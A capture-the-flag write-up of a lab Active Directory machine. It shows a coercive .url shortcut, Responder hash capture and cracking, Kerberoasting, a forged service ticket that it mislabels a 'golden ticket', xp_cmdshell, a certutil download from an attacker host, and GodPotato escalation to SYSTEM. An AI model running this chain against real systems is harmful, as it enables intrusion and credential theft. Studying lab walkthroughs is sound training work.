# Breach Writeup

## Machine Information

| Machine | Breach |
|---|---|
| OS | Windows Server 2022 Build 20348 (Domain Controller) |
| Difficulty | Medium |
| Target | 10.129.91.188 (`BREACHDC`, domain `breach.vl`) |

> [!Note]
> This is a complete walkthrough of the machine, including the dead ends, wrong turns, and retries I hit along the way. enjoy...

---

## Enumeration

### Nmap

I started with a service scan against the domain controller.

```
Host is up (0.028s latency).
Not shown: 986 filtered tcp ports (no-response)
PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-16 03:42:36Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: breach.vl, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: breach.vl, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
3389/tcp open  ms-wbt-server Microsoft Terminal Services
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
Service Info: Host: BREACHDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

The host banner already named the domain, `breach.vl`. I confirmed the web service was a stock IIS page and set up the domain variable and a hosts entry for name resolution.

```bash
whatweb http://$ip
export domain="breach.vl"
sudo nano /etc/hosts
```

```
http://10.129.91.188 [200 OK] Country[RESERVED][ZZ], HTTPServer[Microsoft-IIS/10.0], IP[10.129.91.188], Microsoft-IIS[10.0], Title[IIS Windows Server]
```

### Guest SMB and Share Enumeration

Null and guest sessions were both accepted, which was the first real foothold.

```bash
nxc smb $ip -u '' -p ''
nxc smb $ip -u 'guest' -p ''
```

```
SMB  10.129.91.188  445  BREACHDC  [*] Windows Server 2022 Build 20348 x64 (name:BREACHDC) (domain:breach.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB  10.129.91.188  445  BREACHDC  [+] breach.vl\:
SMB  10.129.91.188  445  BREACHDC  [+] breach.vl\guest:
```

The share list showed one writable share named `share`, plus a readable `Users` share.

```bash
nxc smb $ip -u 'guest' -p '' --shares
```

```
SMB  10.129.91.188  445  BREACHDC  Share           Permissions     Type       Remark
SMB  10.129.91.188  445  BREACHDC  -----           -------------   -------    ---------------
SMB  10.129.91.188  445  BREACHDC  ADMIN$                          DISKTREE   Remote Admin
SMB  10.129.91.188  445  BREACHDC  C$                              DISKTREE   Default share
SMB  10.129.91.188  445  BREACHDC  IPC$            READ            IPC        Remote IPC
SMB  10.129.91.188  445  BREACHDC  NETLOGON                        DISKTREE   Logon server share
SMB  10.129.91.188  445  BREACHDC  share           READ,WRITE      DISKTREE
SMB  10.129.91.188  445  BREACHDC  SYSVOL                          DISKTREE   Logon server share
SMB  10.129.91.188  445  BREACHDC  Users           READ            DISKTREE
```

I brute-forced the RIDs to get the user list, including a service account that became important later.

```bash
nxc smb $ip -u 'guest' -p '' --rid-brute > rid.txt
grep '(SidTypeUser)' rid.txt | cut -d'\' -f2 | cut -d' ' -f1 > users.txt
```

```
Administrator
Guest
krbtgt
BREACHDC$
Claire.Pope
Julia.Wong
Hilary.Reed
Diana.Pope
Jasmine.Price
George.Williams
```

The rest of the list included `Lawrence.Kaur`, `Jasmine.Slater`, `Hugh.Watts`, `Christine.Bruce`, and `svc_mssql`.

### Dead Ends in the Early Enumeration

AS-REP roasting returned nothing. No user had `UF_DONT_REQUIRE_PREAUTH` set, and `krbtgt` came back as revoked.

```bash
GetNPUsers.py breach.vl/ -request -usersfile users.txt -dc-ip $ip -outputfile asrep.txt -format hashcat
```

```
[-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User Guest doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User Julia.Wong doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User svc_mssql doesn't have UF_DONT_REQUIRE_PREAUTH set
```

The GPP modules failed with access denied over the guest session and found nothing through SYSVOL, and `ldap-checker` could only report that an unauthenticated bind was required.

```bash
nxc smb $ip -u 'guest' -p '' -M gpp_privileges
nxc smb $ip -u 'guest' -p '' -M gpp_password
nxc smb $ip -u 'guest' -p '' -M gpp_autologin
nxc ldap $ip -u 'guest' -p '' -M ldap-checker
```

```
GPP_PRIV...  [-] Failed to list shares: SMB SessionError: code: 0xc0000022 - STATUS_ACCESS_DENIED
GPP_PASS...  [*] Searching SYSVOL share for potential XML files containing passwords
GPP_AUTO...  [*] Searching SYSVOL share for Registry.xml
LDAP-CHE...  [-] [REMOVED] Now natively supported in the host banner
```

I tried plain `gpp_autologin` as a standalone command once and got `zsh: command not found`, then reran it correctly through NetExec.

The share spider downloaded 29 files and found 63 folders, but nothing useful came out of it. The interesting content was inside the writable `share`, which the spider did not download by default, so I left that for manual inspection.

```bash
nxc smb $ip -u 'guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True
```

```
SPIDER_PLUS  [*] SMB Shares:           7 (ADMIN$, C$, IPC$, NETLOGON, share, SYSVOL, Users)
SPIDER_PLUS  [*] SMB Readable Shares:  3 (IPC$, share, Users)
SPIDER_PLUS  [*] SMB Writable Shares:  1 (share)
SPIDER_PLUS  [*] Total folders found:  63
SPIDER_PLUS  [*] Total files found:    67
SPIDER_PLUS  [*] Downloads successful: 29
```

---

## Initial Foothold

### UNC Path Coercion with an Internet Shortcut

Inside `share\transfer` I could see per-user folders for `claire.pope`, `diana.pope`, and `julia.wong`. Reading into the other users' folders returned `NT_STATUS_ACCESS_DENIED`, but the top-level `transfer` folder was writable.

![Transfer Folder and Access Denied on Other Users](./images/share_julia.png)

I wrote a `.url` Internet Shortcut whose `IconFile` and `WorkingDirectory` values pointed at a UNC path on my own machine. When Windows renders the shortcut, it tries to fetch the icon over SMB from that path and authenticates to the attacker, handing over a NetNTLMv2 response.

```bash
cat tes.url
```

```
[InternetShortcut]
URL=http://example.com
WorkingDirectory=\\10.10.15.222\share
IconFile=\\10.10.15.222\share\x.ico
IconIndex=1
```

![Internet Shortcut Pointing at the Attacker UNC Path](./images/tesurl.png)

I uploaded it into the writable transfer folder with the guest session.

```bash
smbclient //$ip/share -U "breach.vl/guest%"
smb: \> cd transfer
smb: \> put tes.url
```

```
putting file tes.url as \transfer\tes.url (1.9 kB/s) (average 1.9 kB/s)
```

With Responder listening on `tun0`, the icon fetch backfired exactly as intended and produced a NetNTLMv2 response for `BREACH\Julia.Wong`.

```bash
sudo responder -I tun0
```

```
[SMB] NTLMv2-SSP Client   : 10.129.91.188
[SMB] NTLMv2-SSP Username : BREACH\Julia.Wong
[SMB] NTLMv2-SSP Hash     : Julia.Wong::BREACH:059bbf122736c062:0235FD33BA56C4BBC14DEEC05792F31A:010100000000000000BE382F548DDD0119395B422072C3CE000000000200080031004B004D00430001001E00570049004E002D00500059003900440052005700480055004A004100570004003400570049004E002D00500059003900440052005700480055004A00410057002E0031004B004D0043002E004C004F00430041004C000300140031004B004D0043002E004C004F00430041004C000500140031004B004D0043002E004C004F00430041004C000700080000BE382F548DDD0106000400020000000800300030000000000000000100000000200000B620D53E2EEDC84DD6554568C414979228151350542C731F58E9CD0CED7839550A001000000000000000000000000000000000000900220063006900660073002F00310030002E00310030002E00310035002E003200320032000000000000000000
[*] Skipping previously captured hash for BREACH\Julia.Wong
```

![Julia.Wong NetNTLMv2 Captured by Responder](./images/hash_captured.png)

Hashcat cracked the response almost instantly with the wordlist.

```bash
hashcat -m 5600 -a 0 hash.txt /opt/rockyou.txt
```

```
JULIA.WONG::BREACH:059bbf122736c062:0235fd33ba56c4bbc14deec05792f31a:...:Computer1
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
```

![Julia.Wong Password Cracked to Computer1](./images/cracked.png)

### Julia.Wong and the User Flag

The password worked over SMB, and the share permissions expanded to include readable NETLOGON and SYSVOL.

```bash
nxc smb $ip -u $user -p $pw --shares
```

```
SMB  10.129.91.188  445  BREACHDC  [+] breach.vl\Julia.Wong:Computer1
SMB  10.129.91.188  445  BREACHDC  NETLOGON  READ  DISKTREE  Logon server share
SMB  10.129.91.188  445  BREACHDC  share     READ,WRITE  DISKTREE
SMB  10.129.91.188  445  BREACHDC  SYSVOL    READ  DISKTREE  Logon server share
```

I went back to the share and read Julia's own folder, which now contained `user.txt`.

```bash
smbclient //$ip/share -U "breach.vl/$user%$pw"
smb: \> cd transfer
smb: \> cd julia.wong
smb: \> dir
smb: \> get user.txt
cat user.txt
```

```
smb: \transfer\julia.wong\> dir
  .                                   D        0  Thu Apr 17 07:38:12 2025
  ..                                  D        0  Wed Dec 16 11:52:17 2026
  user.txt                            A       32  Thu Apr 17 07:38:22 2025

getting file \transfer\julia.wong\user.txt of size 32 as user.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
```

```
55d33e52bc5fa7a687b9f0dcfa103dda
```

![User Flag Retrieved from Julia.Wong Folder](./images/user.png)

---

## Privilege Escalation

### Kerberoasting svc_mssql

I collected BloodHound data with bloodyAD to map the domain relationships.

```bash
bloodyad --host $ip -u $user -p $pw get bloodhound
```

One of the users from the RID list, `svc_mssql`, stood out because service accounts are often configured with an SPN.

```bash
bloodyad --host $ip -u $user -p $pw get object 'svc_mssql' --attr servicePrincipalName
```

```
distinguishedName: CN=svc_mssql,CN=Users,DC=breach,DC=vl
servicePrincipalName: MSSQLSvc/breachdc.breach.vl:1433
```

![svc_mssql SPN Confirmed](./images/check_target_to_kerberoast.png)

I requested service tickets for every user in the list. Most had no SPN, the `krbtgt` and `BREACHDC$` tickets came back in AES, and the one that mattered was the RC4 ticket for `svc_mssql`.

```bash
GetUserSPNs.py $domain/$user:$pw -request -usersfile users.txt -dc-ip $ip
```

```
[-] Principal: Administrator - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN
[-] Principal: Julia.Wong - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN
$krb5tgs$18$krbtgt$BREACH.VL$*krbtgt*$...
$krb5tgs$18$BREACHDC$$BREACH.VL$*BREACHDC$*$...
$krb5tgs$23$*svc_mssql$BREACH.VL$svc_mssql*$9c698faa588928a7334d0837ccae3cd6$...
```

![Kerberoastable Service Principal Names](./images/kerberoasting.png)

Hashcat recovered the service account password.

```bash
hashcat -m 13100 -a 0 hash.txt /opt/rockyou.txt
```

```
$krb5tgs$23$*svc_mssql$BREACH.VL$svc_mssql*$9c698faa...d3d0ec:Trustno1
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
```

![svc_mssql Service Ticket Cracked to Trustno1](./images/cracked_mssql.png)

### Golden Ticket to SQL Administrator

I used `Trustno1` to authenticate to the SQL instance, but the session came in as `guest`, which was not enough to enable command execution.

```bash
mssqlclient.py "breach.vl/svc_mssql:$hash@$ip" -windows-auth -dc-ip $ip
```

```
[*] Encryption required, switching to TLS
[*] INFO(BREACHDC\SQLEXPRESS): Line 1: Changed database context to 'master'.
SQL (BREACH\svc_mssql  guest@master)>
```

The next idea was to forge a Kerberos golden ticket. I converted the recovered password to an NT hash with pypykatz, which I installed through pipx.

```bash
pipx install pypykatz
pipx ensurepath
pypykatz crypto nt Trustno1
```

```
69596c7aa1e8daee17f8e78870e25a5c
```

With that hash, the known domain SID, and the Administrator RID of 500, `ticketer.py` minted a TGT for Administrator.

```bash
ticketer.py -nthash 69596c7aa1e8daee17f8e78870e25a5c \
  -spn MSSQLSvc/breachdc.breach.vl -domain breachdc.breach.vl \
  -dc-ip $ip -user-id 500 Administrator \
  -domain-sid S-1-5-21-2330692793-3312915120-706255856
export KRB5CCNAME=Administrator.ccache
```

```
[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for breachdc.breach.vl/Administrator
[*] Signing/Encrypting final ticket
[*] Saving/Updating ticket in Administrator.ccache
```

![Golden Ticket Generated for Administrator](./images/ticketer.png)

Using the cached ticket, I reconnected to SQL and this time landed as `dbo`, which is the database owner and gives the rights needed to change server configuration.

```bash
mssqlclient.py -k -no-pass -windows-auth breachdc.breach.vl
```

```
SQL (BREACH\Administrator  dbo@master)>
```

### xp_cmdshell and SeImpersonatePrivilege

I enabled advanced options and `xp_cmdshell`, then had to correct my syntax before the stored procedure would run.

```sql
EXEC sp_configure 'show advanced options', 1;
RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1;
RECONFIGURE;
EXEC 'xp_cmdshell', whoami
EXEC 'xp_cmdshell' whoami;
EXEC 'xp_cmdshell' 'whoami';
EXEC xp_cmdshell 'whoami';
```

```
INFO(BREACHDC\SQLEXPRESS): Configuration option 'show advanced options' changed from 0 to 1.
INFO(BREACHDC\SQLEXPRESS): Configuration option 'xp_cmdshell' changed from 0 to 1.
ERROR(BREACHDC\SQLEXPRESS): Line 1: Incorrect syntax near 'xp_cmdshell'.
ERROR(BREACHDC\SQLEXPRESS): Line 1: Incorrect syntax near 'xp_cmdshell'.
ERROR(BREACHDC\SQLEXPRESS): Line 1: Incorrect syntax near 'xp_cmdshell'.
output
----------------
breach\svc_mssql
NULL
```

The command shell was running as the SQL service account, `breach\svc_mssql`. Checking its privileges showed `SeImpersonatePrivilege` enabled, which is exactly what a token impersonation potato attack needs.

```sql
EXEC xp_cmdshell 'whoami /priv';
```

```
Privilege Name                Description                               State
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeMachineAccountPrivilege     Add workstations to domain                Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeCreateGlobalPrivilege       Create global objects                     Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled
```

![xp_cmdshell Enabled and SeImpersonatePrivilege Available](./images/xp_cmdshell.png)

---

## Root

### GodPotato to SYSTEM

I hosted GodPotato (`gp.exe`) on my attacker machine and pulled it down with `certutil` through `xp_cmdshell`. After the download, `dir C:\programdata` confirmed the 57,344-byte binary was on disk.

```sql
EXEC xp_cmdshell 'certutil -f -urlcache http://10.10.15.222:8000/gp.exe C:\programdata\gp.exe';
EXEC xp_cmdshell 'dir C:\programdata';
```

```
****  Online  ****
CertUtil: -URLCache command completed successfully.
12/16/2026  07:00 AM            57,344 gp.exe
```

![GodPotato Downloaded with certutil](./images/certutil.png)

Running it against `cmd /c whoami` exploited the DCOM RPC endpoint and hijacked a SYSTEM token.

```sql
EXEC xp_cmdshell 'C:\programdata\.\gp.exe -cmd "cmd /c whoami"';
```

```
[*] CurrentUser: NT AUTHORITY\NETWORK SERVICE
[*] CurrentsImpersonationLevel: Impersonation
[*] Start Search System Token
[*] PID : 908 Token:0x744  User: NT AUTHORITY\SYSTEM ImpersonationLevel: Impersonation
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
nt authority\system
```

![GodPotato Escalates to NT AUTHORITY\SYSTEM](./images/nt_authority_system.png)

With SYSTEM, I read the root flag from the Administrator desktop.

```sql
EXEC xp_cmdshell 'C:\programdata\.\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"';
```

```
[*] Find System Token : True
[*] CurrentUser: NT AUTHORITY\SYSTEM
fc98f418f94f8cdb9a30ef026fe64345
```

![Root Flag Captured as SYSTEM](./images/root.png)

---

## Lessons Learned

**A writable share plus an icon path is an authentication relay waiting to happen.** The `.url` shortcut with `IconFile` pointing at my UNC path made the DC authenticate to me on its own, which turned a guest write primitive into a domain user's credentials.

**Responder and a wordlist can carry the entire foothold.** The captured NetNTLMv2 response needed no exploit at all, just `hashcat -m 5600` and a weak password.

**Kerberoastable service accounts are a direct path to service privileges.** `svc_mssql` exposed exactly one SPN, and the RC4 ticket cracked to a password that unlocked the SQL instance.

**A cracked service password becomes a domain-wide credential once the SID and RID are known.** Converting `Trustno1` to an NT hash with pypykatz and forging a ticket for RID 500 skipped the need to ever compromise Administrator directly.

**`SeImpersonatePrivilege` is a reliable final step.** `xp_cmdshell` ran as the SQL service account, but that account held the privilege GodPotato needed to steal a SYSTEM token from the DCOM service.

---

## Tools & References

| Tool | Purpose |
|---|---|
| **nmap** | Port and service enumeration |
| **whatweb** | Web service fingerprinting |
| **NetExec (`nxc`)** | Guest/null SMB validation, share listing, RID brute force, GPP and LDAP checks, share spidering |
| **smbclient** | Manual share browsing and file upload/download |
| **Responder** | Capturing NetNTLMv2 authentication triggered by the UNC icon path |
| **hashcat** | Offline cracking of NetNTLMv2 and Kerberos service tickets |
| **Impacket (`GetNPUsers.py`, `GetUserSPNs.py`, `ticketer.py`, `mssqlclient.py`)** | AS-REP checks, Kerberoasting, golden ticket forging, SQL interaction |
| **bloodyAD** | BloodHound collection and LDAP object queries |
| **pypykatz** | Converting the recovered plaintext password into an NT hash |
| **GodPotato** | DCOM token impersonation from `SeImpersonatePrivilege` to SYSTEM |
| **certutil** | Downloading the GodPotato binary through `xp_cmdshell` |

**References:**

- [GodPotato GitHub Repository](https://github.com/BeichenDream/GodPotato)
- [Impacket GitHub Repository](https://github.com/fortra/impacket)
- [NetExec GitHub Repository](https://github.com/Pennyw0rth/NetExec)
